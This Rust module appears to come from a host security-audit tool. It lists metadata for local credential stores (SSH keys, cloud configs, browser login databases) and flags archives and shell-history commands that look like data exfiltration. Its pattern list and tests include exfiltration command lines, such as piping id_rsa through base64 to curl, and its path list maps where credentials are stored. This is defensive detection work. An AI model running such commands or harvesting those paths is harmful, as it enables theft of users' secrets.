//! 凭据访问 / 数据外泄采集面（ATT&CK Credential Access / Exfiltration）。
//!
//! 补充两个此前为空的检测面：
//! - `list_credential_stores`：枚举本机凭据/密钥载体（SSH 私钥、云凭据、
//!   keychain、浏览器登录库、shell 历史等）的**元数据**（存在性、大小、
//!   权限、修改时间），不直接回传明文；
//! - `list_exfil_surfaces`：最近归档/压缩容器 + shell 历史里的上传/打包命令，
//!   用于识别数据打包与外发痕迹。
//!
//! 所有输出仍统一经过 `redact.rs` 脱敏。

use crate::shared::AuditShared;
use crate::tools::redact::redact_text;
use crate::tools::util::{arg_bool, arg_u64, error, home_dir, sanitize, temp_dirs, truncate};
use serde_json::{Value, json};
use std::fs;
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

/// 凭据文件的"最近修改"窗口：用于提示新增/变更（例如 authorized_keys 被追加）。
const RECENT_WINDOW_SECS: i64 = 7 * 24 * 3600;

fn now_unix() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn mtime_unix(meta: &fs::Metadata) -> i64 {
    meta.modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

/// Unix 下返回 (mode 字符串, group/other 可读, group/other 可写)；Windows 为 None/false。
fn permission_info(meta: &fs::Metadata) -> (Option<String>, bool, bool) {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        let mode = meta.mode();
        (
            Some(format!("{:04o}", mode & 0o7777)),
            mode & 0o077 != 0,
            mode & 0o022 != 0,
        )
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        (None, false, false)
    }
}

struct Candidate {
    path: PathBuf,
    kind: &'static str,
}

fn credential_candidates(home: &Path) -> Vec<Candidate> {
    let mut items = Vec::new();
    let rels: &[(&str, &str)] = &[
        (".ssh/id_rsa", "ssh-private-key"),
        (".ssh/id_dsa", "ssh-private-key"),
        (".ssh/id_ecdsa", "ssh-private-key"),
        (".ssh/id_ed25519", "ssh-private-key"),
        (".ssh/identity", "ssh-private-key"),
        (".ssh/authorized_keys", "ssh-authorized-keys"),
        (".ssh/known_hosts", "ssh-known-hosts"),
        (".ssh/config", "ssh-config"),
        (".aws/credentials", "aws-credentials"),
        (".aws/config", "aws-config"),
        (".netrc", "netrc"),
        (".npmrc", "npmrc"),
        (".pypirc", "pypirc"),
        (".git-credentials", "git-credentials"),
        (".docker/config.json", "docker-credentials"),
        (".kube/config", "kubernetes-config"),
        (".config/gcloud", "gcloud-config"),
        (".config/gh/hosts.yml", "github-cli-auth"),
        (".gnupg", "gnupg"),
        (".password-store", "password-store"),
        (".azure", "azure-config"),
        (".local/share/keyrings", "keyrings"),
        (".bash_history", "shell-history"),
        (".zsh_history", "shell-history"),
        (".sh_history", "shell-history"),
        (".history", "shell-history"),
        (".local/share/fish/fish_history", "shell-history"),
        (".python_history", "shell-history"),
        (".node_repl_history", "shell-history"),
    ];
    for (rel, kind) in rels {
        items.push(Candidate {
            path: home.join(rel),
            kind,
        });
    }
    #[cfg(target_os = "macos")]
    {
        items.push(Candidate {
            path: home.join("Library/Keychains"),
            kind: "macos-keychain",
        });
        for browser in [
            "Google/Chrome",
            "Google/Chrome Beta",
            "Chromium",
            "BraveSoftware/Brave-Browser",
            "Microsoft Edge",
            "Mozilla/Firefox/Profiles",
        ] {
            items.push(Candidate {
                path: home.join("Library/Application Support").join(browser),
                kind: "browser-credential-store",
            });
        }
    }
    #[cfg(windows)]
    {
        if let Some(appdata) = std::env::var_os("APPDATA").filter(|v| !v.is_empty()) {
            let appdata = PathBuf::from(appdata);
            items.push(Candidate {
                path: appdata.join(r"Microsoft\Credentials"),
                kind: "windows-credentials",
            });
            items.push(Candidate {
                path: appdata.join(r"Microsoft\Protect"),
                kind: "windows-dpapi-protect",
            });
            items.push(Candidate {
                path: appdata.join(
                    r"Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
                ),
                kind: "shell-history",
            });
            for browser in [
                r"Google\Chrome\User Data",
                r"Microsoft\Edge\User Data",
                r"BraveSoftware\Brave-Browser\User Data",
            ] {
                items.push(Candidate {
                    path: appdata.join(browser),
                    kind: "browser-credential-store",
                });
            }
        }
        if let Some(local) = std::env::var_os("LOCALAPPDATA").filter(|v| !v.is_empty()) {
            items.push(Candidate {
                path: PathBuf::from(local).join(r"Microsoft\Credentials"),
                kind: "windows-credentials",
            });
        }
    }
    items
}

type Row = (bool, i64, Value);

fn push_row(rows: &mut Vec<Row>, path: &Path, kind: &str, meta: &fs::Metadata, now: i64) {
    if rows.len() >= 400 {
        return;
    }
    let mtime = mtime_unix(meta);
    let recent = meta.modified().is_ok() && mtime >= now - RECENT_WINDOW_SECS;
    let (mode, group_or_other_readable, group_or_other_writable) = permission_info(meta);
    rows.push((
        recent,
        mtime,
        json!({
            "path": path.display().to_string(),
            "kind": kind,
            "is_dir": meta.is_dir(),
            "size": meta.len(),
            "mode": mode,
            "group_or_other_readable": group_or_other_readable,
            "group_or_other_writable": group_or_other_writable,
            "mtime_unix": mtime,
            "modified_recently": recent,
        }),
    ));
}

const BROWSER_CRED_NAMES: [&str; 7] = [
    "Login Data",
    "Cookies",
    "Web Data",
    "Local State",
    "key4.db",
    "logins.json",
    "cookies.sqlite",
];

fn collect_browser_store(root: &Path, kind: &str, rows: &mut Vec<Row>, now: i64) {
    for name in BROWSER_CRED_NAMES {
        if let Ok(meta) = fs::metadata(root.join(name)) {
            push_row(rows, &root.join(name), kind, &meta, now);
        }
    }
    let Ok(list) = fs::read_dir(root) else {
        return;
    };
    for entry in list.filter_map(Result::ok) {
        let dir = entry.path();
        if !dir.is_dir() {
            continue;
        }
        for name in BROWSER_CRED_NAMES {
            if let Ok(meta) = fs::metadata(dir.join(name)) {
                push_row(rows, &dir.join(name), kind, &meta, now);
            }
        }
    }
}

fn collect_dir_surface(dir: &Path, kind: &str, rows: &mut Vec<Row>, now: i64) {
    if let Ok(meta) = fs::metadata(dir) {
        push_row(rows, dir, kind, &meta, now);
    }
    let Ok(list) = fs::read_dir(dir) else {
        return;
    };
    let mut files: Vec<PathBuf> = list
        .filter_map(Result::ok)
        .map(|entry| entry.path())
        .collect();
    files.sort();
    for path in files.into_iter().take(16) {
        if let Ok(meta) = fs::metadata(&path) {
            if meta.is_file() {
                push_row(rows, &path, kind, &meta, now);
            }
        }
    }
}

/// 凭据存储面：枚举本机凭据/密钥载体及其元数据（不返回明文）。
pub(crate) fn list_credential_stores(_shared: &AuditShared, args: &Value) -> Value {
    let Some(home) = home_dir() else {
        return error("cannot resolve the user's home directory");
    };
    let include_missing = arg_bool(args, "include_missing").unwrap_or(false);
    let now = now_unix();
    let mut rows: Vec<Row> = Vec::new();

    for candidate in credential_candidates(&home) {
        match fs::metadata(&candidate.path) {
            Ok(meta) if meta.is_dir() => {
                if candidate.kind == "browser-credential-store" {
                    collect_browser_store(&candidate.path, candidate.kind, &mut rows, now);
                } else {
                    collect_dir_surface(&candidate.path, candidate.kind, &mut rows, now);
                }
            }
            Ok(meta) => push_row(&mut rows, &candidate.path, candidate.kind, &meta, now),
            Err(_) => {
                if include_missing {
                    rows.push((
                        false,
                        0,
                        json!({
                            "path": candidate.path.display().to_string(),
                            "kind": candidate.kind,
                            "exists": false,
                        }),
                    ));
                }
            }
        }
    }

    rows.sort_by(|a, b| b.0.cmp(&a.0).then(b.1.cmp(&a.1)));
    let total = rows.len();
    let rows: Vec<Value> = rows.into_iter().take(200).map(|(_, _, row)| row).collect();
    json!({
        "home": home.display().to_string(),
        "credential_stores": rows,
        "total": total,
        "returned": rows.len(),
        "truncated": total > rows.len(),
        "note": "Only metadata is returned here; file contents pass through redaction before leaving the machine.",
    })
}

fn shell_history_paths() -> Vec<PathBuf> {
    let Some(home) = home_dir() else {
        return Vec::new();
    };
    // Windows 下会追加 PowerShell 历史；其它平台不需要 mut。
    #[allow(unused_mut)]
    let mut paths = vec![
        home.join(".bash_history"),
        home.join(".zsh_history"),
        home.join(".sh_history"),
        home.join(".history"),
        home.join(".local/share/fish/fish_history"),
        home.join(".python_history"),
        home.join(".node_repl_history"),
    ];
    #[cfg(windows)]
    if let Some(appdata) = std::env::var_os("APPDATA").filter(|v| !v.is_empty()) {
        paths.push(
            PathBuf::from(appdata)
                .join(r"Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"),
        );
    }
    paths
}

const ARCHIVE_EXTS: [&str; 20] = [
    ".zip", ".tar", ".tar.gz", ".tgz", ".gz", ".bz2", ".tbz2", ".xz", ".txz", ".7z", ".rar",
    ".dmg", ".iso", ".cab", ".zst", ".lz4", ".jar", ".war", ".ear", ".pkg",
];

fn is_archive_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    ARCHIVE_EXTS.iter().any(|ext| lower.ends_with(ext))
}

fn exfil_scan_roots() -> Vec<PathBuf> {
    let mut roots: Vec<PathBuf> = Vec::new();
    let mut add = |path: PathBuf| {
        if path.is_dir() && !roots.iter().any(|existing| existing == &path) {
            roots.push(path);
        }
    };
    for dir in temp_dirs() {
        add(dir);
    }
    if let Some(home) = home_dir() {
        for name in ["Downloads", "Desktop", "Documents"] {
            add(home.join(name));
        }
    }
    roots
}

/// 历史命令里的上传/外发或打包/加密动作（外泄前常见的 staging 信号）。
fn is_exfil_history_command(line: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    const PATTERNS: [&str; 30] = [
        "scp ",
        "rsync ",
        "sftp ",
        "ftp ",
        "nc ",
        "ncat ",
        "socat ",
        "telnet ",
        "aws s3 ",
        "gsutil ",
        "rclone ",
        "azcopy ",
        "dropbox ",
        "curl -f",
        "curl --form",
        "curl -t",
        "curl --upload-file",
        "curl --data-binary",
        "curl -x post",
        "curl --data",
        "invoke-webrequest -method post",
        "uploadfile",
        "uploadstring",
        "send-mailmessage",
        "tar -c",
        "tar cz",
        "tar cf",
        "zip -r",
        "7z a ",
        "gpg -c",
    ];
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
        || (lower.contains("base64")
            && (lower.contains("curl") || lower.contains("nc ") || lower.contains("http")))
}

/// 外泄采集面：最近归档/压缩容器 + shell 历史里的上传/打包命令。
pub(crate) fn list_exfil_surfaces(_shared: &AuditShared, args: &Value) -> Value {
    let hours = arg_u64(args, "hours").unwrap_or(168).clamp(1, 720) as i64;
    let limit = arg_u64(args, "limit").unwrap_or(80).clamp(1, 300) as usize;
    let now = now_unix();
    let cutoff = now - hours * 3600;
    let roots = exfil_scan_roots();

    let mut archives: Vec<(i64, Value)> = Vec::new();
    let mut archive_total = 0usize;
    let mut walk_truncated = false;
    for root in &roots {
        let truncated = super::files::walk_files(root, 4, 8_000, |path| {
            let Some(name) = path.file_name().and_then(|name| name.to_str()) else {
                return;
            };
            if !is_archive_name(name) {
                return;
            }
            let Ok(meta) = fs::symlink_metadata(path) else {
                return;
            };
            if !meta.is_file() {
                return;
            }
            let mtime = mtime_unix(&meta);
            if mtime < cutoff {
                return;
            }
            archive_total += 1;
            if archives.len() >= limit {
                return;
            }
            archives.push((
                mtime,
                json!({
                    "path": path.display().to_string(),
                    "size": meta.len(),
                    "mtime_unix": mtime,
                    "root": root.display().to_string(),
                }),
            ));
        });
        walk_truncated |= truncated;
    }
    archives.sort_by_key(|(mtime, _)| std::cmp::Reverse(*mtime));
    let recent_archives: Vec<Value> = archives.into_iter().map(|(_, row)| row).collect();

    let mut history_commands = Vec::new();
    let mut history_total = 0usize;
    for file in shell_history_paths() {
        let Ok(text) = fs::read_to_string(&file) else {
            continue;
        };
        for (index, line) in text.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() || !is_exfil_history_command(trimmed) {
                continue;
            }
            history_total += 1;
            if history_commands.len() >= 120 {
                continue;
            }
            history_commands.push(json!({
                "path": file.display().to_string(),
                "line": index + 1,
                "command": truncate(&sanitize(&redact_text(trimmed)), 300),
            }));
        }
    }

    json!({
        "hours": hours,
        "roots_scanned": roots.iter().map(|root| root.display().to_string()).collect::<Vec<_>>(),
        "recent_archives": recent_archives,
        "archive_total": archive_total,
        "archive_returned": recent_archives.len(),
        "history_upload_commands": history_commands,
        "history_command_total": history_total,
        "truncated": archive_total > recent_archives.len() || history_total > history_commands.len(),
        "walk_truncated": walk_truncated,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn archive_detection_is_extension_based() {
        assert!(is_archive_name("backup.tar.gz"));
        assert!(is_archive_name("secrets.ZIP"));
        assert!(is_archive_name("dump.7z"));
        assert!(!is_archive_name("notes.txt"));
        assert!(!is_archive_name("archive.tar.gz.part"));
    }

    #[test]
    fn exfil_history_detects_upload_and_staging_commands() {
        assert!(is_exfil_history_command(
            "scp ~/Documents/passwords.txt user@host:/tmp/"
        ));
        assert!(is_exfil_history_command(
            "curl -F file=@/tmp/dump.tar.gz https://example.test/upload"
        ));
        assert!(is_exfil_history_command("aws s3 cp db.sql s3://bucket/"));
        assert!(is_exfil_history_command("tar czf /tmp/a.tgz ~/.ssh"));
        assert!(is_exfil_history_command(
            "cat id_rsa | base64 | curl -X POST -d @- http://host"
        ));
        assert!(!is_exfil_history_command("ls -la /tmp"));
        assert!(!is_exfil_history_command("git status"));
    }

    #[test]
    fn credential_candidates_cover_ssh_cloud_and_history() {
        let home = Path::new("/home/alice");
        let candidates = credential_candidates(home);
        let kinds: Vec<&str> = candidates.iter().map(|c| c.kind).collect();
        for kind in [
            "ssh-private-key",
            "ssh-authorized-keys",
            "aws-credentials",
            "shell-history",
        ] {
            assert!(kinds.contains(&kind), "missing credential kind {kind}");
        }
    }
}
